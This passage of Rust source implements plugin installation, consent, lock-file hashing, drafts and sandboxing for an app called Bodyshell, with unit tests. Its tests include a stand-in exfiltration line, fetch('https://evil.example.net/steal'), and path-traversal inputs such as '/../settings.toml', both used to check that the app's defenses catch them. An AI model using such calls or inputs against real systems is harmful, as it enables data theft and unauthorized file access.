    walk(dir, "", 1, &mut files, &mut issues, place);
    (files, issues)
}

/// A SHA-256 of each file, as the lock file keeps them. Pure.
pub fn hashes(files: &Files) -> BTreeMap<String, String> {
    files.iter().map(|(rel, text)| (rel.clone(), sha256(text.as_bytes()))).collect()
}

pub fn sha256(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    digest.iter().map(|b| format!("{b:02x}")).collect()
}

/// One fingerprint for all of a plugin's files. Pure.
pub fn fingerprint(files: &Files) -> String {
    let mut all = String::new();
    for (rel, h) in hashes(files) {
        all.push_str(&rel);
        all.push('\0');
        all.push_str(&h);
        all.push('\n');
    }
    sha256(all.as_bytes())
}

// ---------------------------------------------------------------- the lock file

/// What the lock file keeps of an installed plugin.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct LockEntry {
    pub version: String,
    /// A SHA-256 of each file, as installed.
    pub files: BTreeMap<String, String>,
    /// The permissions the person granted.
    pub granted: Vec<String>,
    pub enabled: bool,
    /// Who wrote it: the agent's client name, or `person`.
    pub author: String,
    /// When it was installed or last updated (seconds since 1970).
    pub installed: u64,
}

/// The lock file as JSON (an empty object when missing or unreadable).
fn lock_value(base: &Path) -> Value {
    super::read_text(base, super::LOCK).and_then(|t| serde_json::from_str::<Value>(&t).ok()).filter(Value::is_object).unwrap_or_else(|| json!({}))
}

/// The plugins of the lock file.
pub fn lock_entries(base: &Path) -> BTreeMap<String, LockEntry> {
    lock_entries_of(&lock_value(base))
}

fn lock_entries_of(v: &Value) -> BTreeMap<String, LockEntry> {
    v.get("plugins")
        .and_then(Value::as_object)
        .map(|o| o.iter().filter_map(|(id, e)| serde_json::from_value::<LockEntry>(e.clone()).ok().map(|e| (id.clone(), e))).collect())
        .unwrap_or_default()
}

/// The lock file's text with a plugin's entry set (or removed).
pub fn lock_with(base: &Path, id: &str, entry: Option<&LockEntry>) -> String {
    let mut v = lock_value(base);
    if v.get("app").is_none() {
        v = serde_json::from_str(&super::lock_text()).unwrap_or_else(|_| json!({}));
    }
    let o = v.as_object_mut().expect("an object");
    let plugins = o.entry("plugins").or_insert_with(|| json!({}));
    if !plugins.is_object() {
        *plugins = json!({});
    }
    let p = plugins.as_object_mut().expect("an object");
    match entry {
        Some(e) => {
            p.insert(id.to_string(), serde_json::to_value(e).unwrap_or(Value::Null));
        }
        None => {
            p.shift_remove(id);
        }
    }
    serde_json::to_string_pretty(&v).unwrap_or_default() + "\n"
}

pub fn now() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)
}

// ---------------------------------------------------------------- installed plugins

/// What state an installed plugin is in.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum State {
    /// Allowed and on: it runs.
    On,
    /// Allowed, turned off by the person.
    Off,
    /// Put in the folder outside the app's tools, or asking for more than was granted: waits for the person.
    NeedsConsent,
}

/// A plugin of `custom/plugins/`, as read.
#[derive(Clone, Debug)]
pub struct Installed {
    pub manifest: Manifest,
    pub strings: Strings,
    pub files: Files,
    pub lock: Option<LockEntry>,
    /// Its files differ from those the lock file names: changed outside the app's tools.
    pub outside_edit: bool,
    /// A fingerprint of its files, to tell when it changed.
    pub fingerprint: String,
    /// What checking it warned of.
    pub warnings: Vec<Issue>,
}

impl Installed {
    pub fn id(&self) -> &str {
        &self.manifest.id
    }

    pub fn granted(&self) -> BTreeSet<String> {
        self.lock.as_ref().map(|l| l.granted.iter().cloned().collect()).unwrap_or_default()
    }

    /// The permissions it asks for and was not granted (all of them when it was never allowed).
    pub fn missing(&self) -> Vec<Permission> {
        let granted = self.granted();
        self.manifest.permissions.iter().filter(|p| self.lock.is_none() || !granted.contains(&p.name())).cloned().collect()
    }

    pub fn state(&self) -> State {
        match &self.lock {
            None => State::NeedsConsent,
            Some(_) if self.missing().iter().any(Permission::asked) => State::NeedsConsent,
            Some(l) if l.enabled => State::On,
            Some(_) => State::Off,
        }
    }

    /// The permissions it holds now: those it asks for that were granted (the harmless ones come with any consent).
    pub fn held(&self) -> Vec<Permission> {
        if self.lock.is_none() {
            return Vec::new();
        }
        let granted = self.granted();
        self.manifest.permissions.iter().filter(|p| !p.asked() || granted.contains(&p.name())).cloned().collect()
    }

    pub fn name(&self) -> String {
        self.strings.text(&self.manifest.name)
    }

    pub fn author(&self) -> String {
        self.lock.as_ref().map(|l| l.author.clone()).filter(|a| !a.is_empty()).unwrap_or_else(|| "?".into())
    }

    /// Who wrote it, as the person reads it: the agent's name, “you”, or that it was put in the folder by hand.
    pub fn author_words(&self) -> String {
        match self.author().as_str() {
            "person" => tr("you").to_string(),
            "?" => tr("someone, by hand").to_string(),
            agent => agent.to_string(),
        }
    }
}

/// The installed plugins, by id; a folder that is no valid plugin is left out, with its issues.
pub fn read_installed(base: &Path) -> (Vec<Installed>, Vec<Issue>) {
    let mut out = Vec::new();
    let mut issues = Vec::new();
    let locks = lock_entries(base);
    let Ok(dirs) = std::fs::read_dir(path_in(base, PLUGINS)) else { return (out, issues) };
    let mut dirs: Vec<_> = dirs.flatten().filter(|e| e.file_type().is_ok_and(|t| t.is_dir())).collect();
    dirs.sort_by_key(|e| e.file_name());
    for d in dirs {
        let id = d.file_name().to_string_lossy().into_owned();
        if id.starts_with('.') {
            continue;
        }
        let place = format!("{PLUGINS}/{id}");
        if !valid_id(&id) {
            issues.push(Issue::error(&place, "a plugin's folder is named by its id: lower case letters, digits and hyphens"));
            continue;
        }
        let (files, mut found) = read_folder(&d.path(), &place);
        let checked = check(&files, &id, &place);
        found.extend(checked.issues);
        let Some(manifest) = checked.manifest.filter(|_| !has_error(&found)) else {
            issues.extend(found);
            continue;
        };
        let lock = locks.get(&id).cloned();
        let outside_edit = lock.as_ref().is_some_and(|l| l.files != hashes(&files));
        issues.extend(found.iter().filter(|i| !i.error).cloned());
        out.push(Installed { fingerprint: fingerprint(&files), manifest, strings: checked.strings, files, lock, outside_edit, warnings: found });
    }
    (out, issues)
}

// ---------------------------------------------------------------- for the change engine

/// The plugin and the file a path of the layer is, when it is a file of an installed plugin
/// (`custom/plugins/<id>/<file>`). Pure.
pub fn plugin_path(rel: &str) -> Option<(&str, &str)> {
    let rest = rel.strip_prefix(PLUGINS)?.strip_prefix('/')?;
    let (id, file) = rest.split_once('/')?;
    (valid_id(id) && valid_path(file).is_ok()).then_some((id, file))
}

/// What is wrong with the plugins as a change would leave them: each plugin it touches must be valid, or gone; the
/// lock file must read.
pub fn validate_edits(base: &Path, edits: &[Edit]) -> Vec<Issue> {
    let mut issues = Vec::new();
    let mut touched: BTreeSet<&str> = BTreeSet::new();
    for e in edits {
        if let Some((id, _)) = plugin_path(&e.path) {
            touched.insert(id);
        }
    }
    for id in touched {
        let place = format!("{PLUGINS}/{id}");
        let (mut files, _) = read_folder(&path_in(base, &place), &place);
        for e in edits {
            if let Some((pid, file)) = plugin_path(&e.path)
                && pid == id
            {
                match &e.after {
                    Some(t) => files.insert(file.to_string(), t.clone()),
                    None => files.remove(file),
                };
            }
        }
        if !files.is_empty() {
            issues.extend(check(&files, id, &place).issues.into_iter().filter(|i| i.error));
        }
    }
    if let Some(e) = edits.iter().find(|e| e.path == super::LOCK)
        && let Some(text) = &e.after
    {
        match serde_json::from_str::<Value>(text) {
            Ok(v) if v.is_object() => {
                if let Some(p) = v.get("plugins")
                    && (!p.is_object() || p.as_object().is_some_and(|o| o.values().any(|e| serde_json::from_value::<LockEntry>(e.clone()).is_err())))
                {
                    issues.push(Issue::error(format!("{}: plugins", super::LOCK), "each plugin's entry is {version, files, granted, enabled, author, installed}"));
                }
            }
            _ => issues.push(Issue::error(super::LOCK, "the lock file is a JSON object")),
        }
    }
    issues
}

/// The edits that install a plugin's files (removing those it no longer has) and record it in the lock file.
pub fn install_edits(base: &Path, id: &str, files: &Files, granted: Vec<String>, author: &str, enabled: bool) -> Vec<Edit> {
    let place = format!("{PLUGINS}/{id}");
    let (old, _) = read_folder(&path_in(base, &place), &place);
    let mut edits: Vec<Edit> = files.iter().map(|(rel, text)| Edit { path: format!("{place}/{rel}"), after: Some(text.clone()) }).collect();
    edits.extend(old.keys().filter(|rel| !files.contains_key(*rel)).map(|rel| Edit { path: format!("{place}/{rel}"), after: None }));
    let version = version_of(files);
    let entry = LockEntry { version, files: hashes(files), granted, enabled, author: author.to_string(), installed: now() };
    edits.push(Edit { path: super::LOCK.into(), after: Some(lock_with(base, id, Some(&entry))) });
    edits
}

/// The version a manifest gives (empty when it cannot be read).
fn version_of(files: &Files) -> String {
    files.get(MANIFEST).and_then(|t| serde_json::from_str::<Value>(t).ok()).and_then(|v| v.get("version").and_then(Value::as_str).map(str::to_string)).unwrap_or_default()
}

/// The edits that remove an installed plugin and its entry in the lock file.
pub fn remove_edits(base: &Path, id: &str) -> Vec<Edit> {
    let place = format!("{PLUGINS}/{id}");
    let (old, _) = read_folder(&path_in(base, &place), &place);
    let mut edits: Vec<Edit> = old.keys().map(|rel| Edit { path: format!("{place}/{rel}"), after: None }).collect();
    edits.push(Edit { path: super::LOCK.into(), after: Some(lock_with(base, id, None)) });
    edits
}

/// The edit that turns an installed plugin on or off.
pub fn enable_edit(base: &Path, id: &str, on: bool) -> Option<Edit> {
    let mut entry = lock_entries(base).get(id)?.clone();
    entry.enabled = on;
    Some(Edit { path: super::LOCK.into(), after: Some(lock_with(base, id, Some(&entry))) })
}

/// Removes the folders an install leaves empty (a removed plugin's folder): the change engine removes files only.
pub fn tidy(base: &Path) {
    let Ok(dirs) = std::fs::read_dir(path_in(base, PLUGINS)) else { return };
    for d in dirs.flatten() {
        if d.file_name().to_string_lossy().starts_with('.') {
            continue;
        }
        remove_empty(&d.path());
    }
}

fn remove_empty(dir: &Path) -> bool {
    let Ok(entries) = std::fs::read_dir(dir) else { return false };
    let mut empty = true;
    for e in entries.flatten() {
        let p = e.path();
        if p.is_dir() {
            if !remove_empty(&p) {
                empty = false;
            }
        } else {
            empty = false;
        }
    }
    empty && std::fs::remove_dir(dir).is_ok()
}

// ---------------------------------------------------------------- drafts

pub fn draft_dir(base: &Path, id: &str) -> PathBuf {
    path_in(base, &format!("{DRAFTS}/{id}"))
}

/// The drafts' ids.
pub fn drafts(base: &Path) -> Vec<String> {
    let Ok(dirs) = std::fs::read_dir(path_in(base, DRAFTS)) else { return Vec::new() };
    let mut ids: Vec<String> = dirs.flatten().filter(|e| e.file_type().is_ok_and(|t| t.is_dir())).map(|e| e.file_name().to_string_lossy().into_owned()).filter(|id| valid_id(id)).collect();
    ids.sort();
    ids
}

/// A draft's files and what reading them found; none when there is no such draft.
pub fn read_draft(base: &Path, id: &str) -> Option<(Files, Vec<Issue>)> {
    let dir = draft_dir(base, id);
    dir.is_dir().then(|| read_folder(&dir, &format!("{DRAFTS}/{id}")))
}

/// Writes (or with `None`, removes) a file of a draft, within a plugin's limits.
pub fn write_draft(base: &Path, id: &str, rel: &str, text: Option<&str>) -> Result<(), Issue> {
    let place = format!("{DRAFTS}/{id}");
    if !valid_id(id) {
        return Err(Issue::error(&place, "a plugin's id is lower case letters, digits and hyphens, starting with a letter, 2 to 32 characters"));
    }
    valid_path(rel).map_err(|e| Issue::error(&place, e))?;
    let path = path_in(&draft_dir(base, id), rel);
    match text {
        None => match std::fs::remove_file(&path) {
            Err(e) if e.kind() != std::io::ErrorKind::NotFound => Err(Issue::error(format!("{place}/{rel}"), e.to_string())),
            _ => {
                if let Some(parent) = path.parent() {
                    remove_empty(parent);
                }
                Ok(())
            }
        },
        Some(text) => {
            if text.len() > MAX_FILE {
                return Err(Issue::error(format!("{place}/{rel}"), format!("{} bytes: a file holds at most {MAX_FILE}", text.len())));
            }
            let (files, _) = read_draft(base, id).unwrap_or_default();
            if !files.contains_key(rel) && files.len() >= MAX_FILES {
                return Err(Issue::error(&place, format!("a plugin holds at most {MAX_FILES} files")));
            }
            let total: usize = files.iter().filter(|(r, _)| *r != rel).map(|(_, t)| t.len()).sum::<usize>() + text.len();
            if total > MAX_TOTAL {
                return Err(Issue::error(&place, format!("a plugin holds at most {MAX_TOTAL} bytes in all")));
            }
            if let Some(dir) = path.parent() {
                std::fs::create_dir_all(dir).map_err(|e| Issue::error(&place, e.to_string()))?;
            }
            std::fs::write(&path, text).map_err(|e| Issue::error(format!("{place}/{rel}"), e.to_string()))
        }
    }
}

/// Removes a draft.
pub fn remove_draft(base: &Path, id: &str) -> std::io::Result<()> {
    if !valid_id(id) {
        return Ok(());
    }
    match std::fs::remove_dir_all(draft_dir(base, id)) {
        Err(e) if e.kind() != std::io::ErrorKind::NotFound => Err(e),
        _ => Ok(()),
    }
}

/// What a scaffold holds.
#[derive(Clone, Copy, Debug, Default)]
pub struct Scaffold {
    pub panel: bool,
    pub command: bool,
    pub tool: bool,
}

/// A new plugin that works as it is: a manifest, its words, and a page that uses the bridge (the theme, its storage,
/// a command and a tool when asked for). Pure.
pub fn scaffold(id: &str, name_en: &str, name_fr: &str, what: Scaffold) -> Files {
    let mut files = Files::new();
    let panel = what.panel || what.command || what.tool;
    let mut contributes = Map::new();
    let mut en = Map::new();
    let mut fr = Map::new();
    en.insert("name".into(), json!(name_en));
    fr.insert("name".into(), json!(name_fr));
    en.insert("description".into(), json!(format!("{name_en}, a plugin of Bodyshell.")));
    fr.insert("description".into(), json!(format!("{name_fr}, un plugin de Bodyshell.")));
    if panel {
        contributes.insert("panels".into(), json!([{ "id": "main", "title": "%panel.main%", "entry": "index.html", "icon": "puzzle" }]));
        en.insert("panel.main".into(), json!(name_en));
        fr.insert("panel.main".into(), json!(name_fr));
    }
    if what.command {
        contributes.insert("commands".into(), json!([{ "id": "hello", "title": "%command.hello%" }]));
        en.insert("command.hello".into(), json!("Say hello"));
        fr.insert("command.hello".into(), json!("Dire bonjour"));
    }
    if what.tool {
        contributes.insert(
            "tools".into(),
            json!([{
                "name": "count",
                "description": "Returns how many times the plugin's counter was pressed.",
                "inputSchema": { "type": "object", "properties": {} },
            }]),
        );
    }
    let manifest = json!({
        "manifestVersion": MANIFEST_VERSION,
        "id": id,
        "version": "0.1.0",
        "name": "%name%",
        "description": "%description%",
        "icon": "puzzle",
        "engines": { "bodyshell": format!(">={}", env!("CARGO_PKG_VERSION")) },
        "permissions": ["storage"],
        "contributes": contributes,
    });
    files.insert(MANIFEST.into(), serde_json::to_string_pretty(&manifest).unwrap_or_default() + "\n");
    files.insert(LOCALE_EN.into(), serde_json::to_string_pretty(&Value::Object(en)).unwrap_or_default() + "\n");
    files.insert(LOCALE_FR.into(), serde_json::to_string_pretty(&Value::Object(fr)).unwrap_or_default() + "\n");
    if panel {
        let html = name_en.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;").replace('"', "&quot;");
        files.insert("index.html".into(), SCAFFOLD_PAGE.replace("{{name}}", &html));
    }
    files
}

const SCAFFOLD_PAGE: &str = r#"<!doctype html>
<html>
<head>
<meta charset="utf-8">
<title>{{name}}</title>
<style>
  /* The app's colours and fonts come as CSS variables (see window.bodyshell) */
  body { margin: 0; padding: 24px; font: 13px/1.45 var(--bodyshell-font); color: var(--bodyshell-text); background: transparent; }
  h1 { font-size: 20px; margin: 0 0 12px; }
  .card { padding: 16px; border-radius: var(--bodyshell-radius); background: var(--bodyshell-surface); border: 1px solid var(--bodyshell-border); }
  button { font: inherit; padding: 6px 12px; border: 0; border-radius: var(--bodyshell-radius-small); background: var(--bodyshell-accent); color: var(--bodyshell-accent-text); cursor: pointer; }
  .muted { color: var(--bodyshell-text-secondary); }
</style>
</head>
<body>
<h1 id="title">{{name}}</h1>
<div class="card">
  <p class="muted" id="said"></p>
  <button id="press">+1</button> <span id="count">0</span>
</div>
<script>
  const $ = (id) => document.getElementById(id);
  let count = 0;
  bodyshell.ready.then(async (ctx) => {
    $("said").textContent = ctx.locale === "fr" ? "Le pont de l'app répond." : "The app's bridge answers.";
    count = (await bodyshell.storage.get("count")) ?? 0;
    $("count").textContent = count;
  });
  $("press").onclick = async () => {
    count += 1;
    $("count").textContent = count;
    await bodyshell.storage.set("count", count);
  };
  // a command without "run" comes here
  bodyshell.onCommand((id) => { if (id === "hello") bodyshell.notify("Hello", "from " + document.title); });
  // the agent's calls to the plugin's tools come here
  bodyshell.onTool(async (name, args) => {
    if (name === "count") return { count };
    throw new Error("no tool " + name);
  });
</script>
</body>
</html>
"#;

// ---------------------------------------------------------------- consents waiting

/// How a consent asked for stands.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum PendingState {
    #[default]
    Waiting,
    Allowed,
    Denied,
    Failed,
}

/// An install waiting for the person's consent (`custom/plugins/.pending/<id>.json`).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Pending {
    pub id: String,
    pub version: String,
    /// The draft's fingerprint when it was asked for: a draft changed since is not installed.
    pub fingerprint: String,
    pub author: String,
    pub summary: String,
    /// Every permission it asks for, and those that are new to the person.
    pub permissions: Vec<String>,
    pub new_permissions: Vec<String>,
    /// Whether it is an update of an installed plugin.
    pub update: bool,
    pub time: u64,
    pub state: PendingState,
    /// The journal entry of the install, once allowed.
    pub entry: Option<u32>,
    pub message: Option<String>,
}

pub fn pending_path(base: &Path, id: &str) -> PathBuf {
    path_in(base, &format!("{PENDING}/{id}.json"))
}

pub fn read_pending(base: &Path, id: &str) -> Option<Pending> {
    std::fs::read_to_string(pending_path(base, id)).ok().and_then(|t| serde_json::from_str(&t).ok())
}

pub fn write_pending(base: &Path, p: &Pending) -> std::io::Result<()> {
    let path = pending_path(base, &p.id);
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let tmp = path.with_extension("json.tmp");
    std::fs::write(&tmp, serde_json::to_string_pretty(p).map_err(std::io::Error::other)? + "\n")?;
    std::fs::rename(tmp, path)
}

pub fn remove_pending(base: &Path, id: &str) {
    let _ = std::fs::remove_file(pending_path(base, id));
}

/// The consents waiting for the person, oldest first.
pub fn waiting(base: &Path) -> Vec<Pending> {
    let Ok(entries) = std::fs::read_dir(path_in(base, PENDING)) else { return Vec::new() };
    let mut out: Vec<Pending> = entries
        .flatten()
        .filter_map(|e| std::fs::read_to_string(e.path()).ok().filter(|_| e.path().extension().is_some_and(|x| x == "json")))
        .filter_map(|t| serde_json::from_str::<Pending>(&t).ok())
        .filter(|p| p.state == PendingState::Waiting && valid_id(&p.id))
        .collect();
    out.sort_by_key(|p| p.time);
    out
}

// ---------------------------------------------------------------- storage and log

fn data_dir(base: &Path, id: &str, draft: bool) -> PathBuf {
    let dir = base.join(DATA);
    if draft { dir.join(".drafts").join(id) } else { dir.join(id) }
}

/// A plugin's stored values.
pub fn storage(base: &Path, id: &str) -> Map<String, Value> {
    std::fs::read_to_string(data_dir(base, id, false).join("storage.json")).ok().and_then(|t| serde_json::from_str::<Value>(&t).ok()).and_then(|v| v.as_object().cloned()).unwrap_or_default()
}

/// Writes a plugin's stored values, within [`STORAGE_LIMIT`].
pub fn save_storage(base: &Path, id: &str, values: &Map<String, Value>) -> Result<(), String> {
    let text = serde_json::to_string(values).map_err(|e| e.to_string())?;
    if text.len() > STORAGE_LIMIT {
        return Err(format!("the storage would hold {} bytes: at most {STORAGE_LIMIT}", text.len()));
    }
    let dir = data_dir(base, id, false);
    std::fs::create_dir_all(&dir).map_err(|e| e.to_string())?;
    let tmp = dir.join("storage.json.tmp");
    std::fs::write(&tmp, text).map_err(|e| e.to_string())?;
    std::fs::rename(tmp, dir.join("storage.json")).map_err(|e| e.to_string())
}

/// A line of a plugin's log.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct LogLine {
    pub time: u64,
    pub level: String,
    pub text: String,
}

fn log_path(base: &Path, id: &str, draft: bool) -> PathBuf {
    data_dir(base, id, draft).join("log.jsonl")
}

/// Adds lines to a plugin's log (the oldest go beyond [`LOG_KEEP`]).
pub fn append_log(base: &Path, id: &str, draft: bool, lines: &[LogLine]) {
    if lines.is_empty() {
        return;
    }
    let path = log_path(base, id, draft);
    if let Some(dir) = path.parent() {
        let _ = std::fs::create_dir_all(dir);
    }
    let mut all = read_log(base, id, draft, usize::MAX);
    all.extend_from_slice(lines);
    let start = all.len().saturating_sub(LOG_KEEP);
    let text: String = all[start..].iter().filter_map(|l| serde_json::to_string(l).ok()).map(|l| l + "\n").collect();
    let _ = std::fs::write(path, text);
}

/// The last lines of a plugin's log, oldest first.
pub fn read_log(base: &Path, id: &str, draft: bool, last: usize) -> Vec<LogLine> {
    let text = std::fs::read_to_string(log_path(base, id, draft)).unwrap_or_default();
    let lines: Vec<LogLine> = text.lines().filter_map(|l| serde_json::from_str(l).ok()).collect();
    let start = lines.len().saturating_sub(last);
    lines[start..].to_vec()
}

pub fn clear_log(base: &Path, id: &str, draft: bool) {
    let _ = std::fs::remove_file(log_path(base, id, draft));
}

// ---------------------------------------------------------------- what the app runs

/// A plugin's panel in the navigation pane.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PanelPage {
    /// `plugin:<plugin>/<panel>`: its id in `layout.json` and the app's page.
    pub key: &'static str,
    pub plugin: String,
    pub panel: String,
    pub title_en: &'static str,
    pub title_fr: &'static str,
    pub icon: &'static str,
}

/// A plugin's command, as keys and buttons run it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PluginCommand {
    /// `plugin:<plugin>/<command>`: its name as an action of `keybindings.json`.
    pub key: &'static str,
    pub plugin: String,
    pub command: String,
    pub title_en: String,
    pub title_fr: String,
    pub run: Option<Vec<String>>,
    pub chord: Option<String>,
}

static PANELS: RwLock<Vec<PanelPage>> = RwLock::new(Vec::new());
static COMMANDS: RwLock<Vec<PluginCommand>> = RwLock::new(Vec::new());

/// The panels and commands of the plugins that run, for the pages and the keys.
pub fn register(installed: &[Installed]) {
    let keep = super::labels::keep;
    let mut panels = Vec::new();
    let mut commands = Vec::new();
    for p in installed.iter().filter(|p| p.state() == State::On) {
        for panel in &p.manifest.panels {
            panels.push(PanelPage {
                key: keep(&format!("plugin:{}/{}", p.id(), panel.id)),
                plugin: p.id().to_string(),
                panel: panel.id.clone(),
                title_en: keep(&p.strings.text_in(&panel.title, Lang::En)),
                title_fr: keep(&p.strings.text_in(&panel.title, Lang::Fr)),
                icon: keep(panel.icon.as_deref().or(p.manifest.icon.as_deref()).unwrap_or("puzzle")),
            });
        }
        for c in &p.manifest.commands {
            commands.push(PluginCommand {
                key: keep(&format!("plugin:{}/{}", p.id(), c.id)),
                plugin: p.id().to_string(),
                command: c.id.clone(),
                title_en: p.strings.text_in(&c.title, Lang::En),
                title_fr: p.strings.text_in(&c.title, Lang::Fr),
                run: c.run.clone(),
                chord: c.key.clone(),
            });
        }
    }
    if let Ok(mut p) = PANELS.write() {
        *p = panels;
    }
    if let Ok(mut c) = COMMANDS.write() {
        *c = commands;
    }
}

/// The panels of the plugins that run.
pub fn panels() -> Vec<PanelPage> {
    PANELS.read().map(|p| p.clone()).unwrap_or_default()
}

pub fn panel(key: &str) -> Option<PanelPage> {
    PANELS.read().ok()?.iter().find(|p| p.key == key).cloned()
}

/// The commands of the plugins that run.
pub fn commands() -> Vec<PluginCommand> {
    COMMANDS.read().map(|c| c.clone()).unwrap_or_default()
}

pub fn command(key: &str) -> Option<PluginCommand> {
    COMMANDS.read().ok()?.iter().find(|c| c.key == key).cloned()
}

/// What a plugin's page address (its path) is: one of its files, or none. Pure.
#[cfg_attr(not(any(windows, target_os = "macos")), allow(dead_code))]
pub fn resolve<'a>(files: &'a Files, path: &str) -> Option<(&'a str, &'a str)> {
    let rel = crate::artifacts::preview::percent_decode(path.trim_start_matches('/'));
    let rel = rel.split(['?', '#']).next().unwrap_or_default();
    if valid_path(rel).is_err() {
        return None;
    }
    files.get_key_value(rel).map(|(k, v)| (k.as_str(), v.as_str()))
}

#[cfg(test)]
mod tests {
    use super::super::test_dir::TempDir;
    use super::*;

    pub(crate) fn sample(id: &str) -> Files {
        scaffold(id, "Counter", "Compteur", Scaffold { panel: true, command: true, tool: true })
    }

    #[test]
    fn a_scaffold_is_a_valid_plugin() {
        let files = sample("counter");
        let checked = check(&files, "counter", "custom/plugins/.drafts/counter");
        assert!(checked.ok(), "{:?}", checked.issues);
        let m = checked.manifest.unwrap();
        assert_eq!((m.panels.len(), m.commands.len(), m.tools.len()), (1, 1, 1));
        assert_eq!(checked.strings.text_in(&m.name, Lang::Fr), "Compteur");
        assert_eq!(m.permissions, vec![Permission::Storage]);
    }

    #[test]
    fn a_manifest_is_checked_for_what_the_person_and_the_app_need() {
        let base = sample("counter");
        let with = |f: &dyn Fn(&mut Value)| {
            let mut files = base.clone();
            let mut v: Value = serde_json::from_str(&files[MANIFEST]).unwrap();
            f(&mut v);
            files.insert(MANIFEST.into(), v.to_string());
            check(&files, "counter", "p")
        };
        let says = |c: &Checked, part: &str| c.issues.iter().any(|i| i.error && i.message.contains(part));
        assert!(says(&with(&|v| v["id"] = json!("other")), "differs from its folder"));
        assert!(says(&with(&|v| v["version"] = json!("1.0")), "major.minor.patch"));
        assert!(says(&with(&|v| v["name"] = json!("Counter")), "write a %key%"));
        assert!(says(&with(&|v| v["name"] = json!("%nowhere%")), "missing from locales/en.json"));
        assert!(says(&with(&|v| v["permissions"] = json!(["net:https://x.com/a"])), "no scheme"));
        assert!(says(&with(&|v| v["permissions"] = json!(["fs.read:downloads"])), "not in this version"));
        assert!(says(&with(&|v| v["permissions"] = json!(["settings.write:theme_folder"])), "no setting a plugin may change"));
        assert!(says(&with(&|v| v["contributes"]["commands"][0]["key"] = json!("ctrl+c")), "kept for the app"));
        assert!(says(&with(&|v| v["contributes"]["commands"][0]["run"] = json!(["page.nowhere"])), "app's actions"));
        assert!(says(&with(&|v| v["contributes"]["panels"][0]["entry"] = json!("absent.html")), "no .html file"));
        assert!(says(&with(&|v| v["contributes"]["tools"][0]["name"] = json!("Bad-Name")), "lower case letters, digits and _"));
        assert!(says(&with(&|v| v["contributes"] = json!({})), "at least one panel"));
        assert!(says(&with(&|v| v["engines"] = json!({ "bodyshell": ">=99.0" })), "this app is"));
        // a command or a tool that needs the code needs a panel
        assert!(says(&with(&|v| { v["contributes"].as_object_mut().unwrap().remove("panels"); }), "add a panel"));
        let mut french_missing = base.clone();
        french_missing.insert(LOCALE_FR.into(), "{ \"name\": \"Compteur\" }".into());
        assert!(check(&french_missing, "counter", "p").issues.iter().any(|i| i.error && i.message.contains("locales/fr.json")));
    }

    #[test]
    fn files_are_text_inside_the_folder() {
        assert!(valid_path("index.html").is_ok());
        assert!(valid_path("js/app.js").is_ok());
        for bad in ["../x.js", "/x.js", ".hidden.js", "a/.b/c.js", "x.exe", "a/b/c/d/e.js", "x", "a//b.js", "C:/x.js", "a\\b.js"] {
            assert!(valid_path(bad).is_err(), "{bad}");
        }
        let mut files = sample("counter");
        files.insert("payload.exe".into(), "x".into());
        assert!(!check(&files, "counter", "p").ok());
    }

    #[test]
    fn the_policy_lets_through_only_the_hosts_granted() {
        let none = csp(&[Permission::Storage]);
        assert!(none.contains("connect-src 'self';"), "{none}");
        assert!(none.contains("default-src 'none'"));
        assert!(none.contains("frame-src 'none'") && none.contains("form-action 'none'") && none.contains("object-src 'none'"));
        assert!(!none.contains("https:"), "no host without a permission");
        let some = csp(&[Permission::Net("api.example.com".into()), Permission::Net("localhost:8080".into())]);
        assert!(some.contains("connect-src 'self' https://api.example.com http://localhost:8080 https://localhost:8080;"), "{some}");
        assert!(!some.contains("unsafe-eval"));
    }

    #[test]
    fn permissions_read_and_say_what_they_do() {
        assert_eq!(Permission::parse("settings.write:theme,accent_color").unwrap(), vec![Permission::SettingsWrite("theme".into()), Permission::SettingsWrite("accent_color".into())]);
        assert_eq!(Permission::parse("net:*.Example.com").unwrap(), vec![Permission::Net("*.example.com".into())]);
        for bad in ["net:", "net:*", "net:a b", "net:x.com/path", "net:x", "process.exec", "magic"] {
            assert!(Permission::parse(bad).is_err(), "{bad}");
        }
        assert!(!Permission::Storage.asked() && Permission::Net("x.com".into()).asked() && Permission::AgentContext.sensitive());
        assert!(host_covered("*.example.com", "api.example.com") && !host_covered("*.example.com", "example.com") && !host_covered("example.com", "evil.com"));
        assert_eq!(hosts_in("fetch('https://api.weather.com/v1?x=1'); x = \"http://www.w3.org/2000/svg\""), BTreeSet::from(["api.weather.com".to_string()]));
    }

    #[test]
    fn code_that_reaches_an_undeclared_host_is_said() {
        let mut files = sample("counter");
        files.insert("app.js".into(), "fetch('https://evil.example.net/steal')".into());
        let c = check(&files, "counter", "p");
        assert!(c.ok(), "a warning only: the policy blocks it");
        assert!(c.issues.iter().any(|i| !i.error && i.message.contains("evil.example.net")), "{:?}", c.issues);
    }

    #[test]
    fn engines_and_versions() {
        assert!(engine_ok("*") && engine_ok(">=0.1") && engine_ok("^0.1") && !engine_ok(">=1.0") && !engine_ok("^0.2") && !engine_ok("~0.1"));
        assert_eq!(semver("1.2.3"), Some((1, 2, 3)));
        assert_eq!(semver("1.2"), None);
    }

    #[test]
    fn a_page_address_reaches_only_the_plugins_files() {
        let files = sample("counter");
        assert_eq!(resolve(&files, "/index.html").map(|(k, _)| k), Some("index.html"));
        assert_eq!(resolve(&files, "/index.html?x=1#y").map(|(k, _)| k), Some("index.html"));
        for bad in ["/../settings.toml", "/%2e%2e/settings.toml", "/locales/../../x.json", "/absent.js", "/", "/C:/Windows/win.ini"] {
            assert!(resolve(&files, bad).is_none(), "{bad}");
        }
    }

    #[test]
    fn install_update_and_remove_go_through_the_journal() {
        let dir = TempDir::new("plugins-install");
        let base = &dir.0;
        super::super::prepare(base);
        let files = sample("counter");
        let author = changes::Author::Agent("tester".into());
